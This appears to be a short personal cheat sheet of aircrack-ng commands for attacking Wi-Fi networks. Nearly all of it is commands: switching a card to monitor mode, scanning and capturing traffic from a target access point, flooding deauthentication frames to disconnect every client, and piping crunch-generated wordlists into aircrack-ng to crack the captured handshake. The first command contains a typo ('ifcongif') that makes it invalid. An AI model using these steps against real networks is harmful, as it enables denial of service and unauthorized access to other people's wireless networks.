Turn the wireless card into monitor mode <br />
`ifcongif wlan0 down` <br />
`iwconfig wlan0 mode monitor` <br />
`ifconfig wlan0 up` <br />

Check the status <br />
`airmon-ng check wlan0` <br />
As a result of this command, if there are processes shown that can interfere and cause issues, you need to kill them by using their process ID. TODO: check if this is really necessary? <br />

Check the wireless networks around <br />
`airodump-ng wlan0` <br />

Perform monitoring on a specific wireless network <br />
`airodump-ng -c <channel#> -w <OutputFilename> --bssid <MACAddress> wlan0` <br />

Deauthenticate all host from a particular wireless access point (AP) <br />
`aireplay-ng -0 0 -a <MACAddress> wlan0` <br /> <br />


https://superuser.com/questions/1376156/aircrack-ng-cant-read-file-or-crunchs-standard-output-fedora <br />
$ airodump-ng <wireless-interface>  <br />
$ airodump-ng -c <channel> --bssid <mac:address> -w <name-for-new-file> <wireless-interface>  <br />
$ crunch <options> | aircrack-ng -w <file.cap> - --bssid <mac:address>  <br />




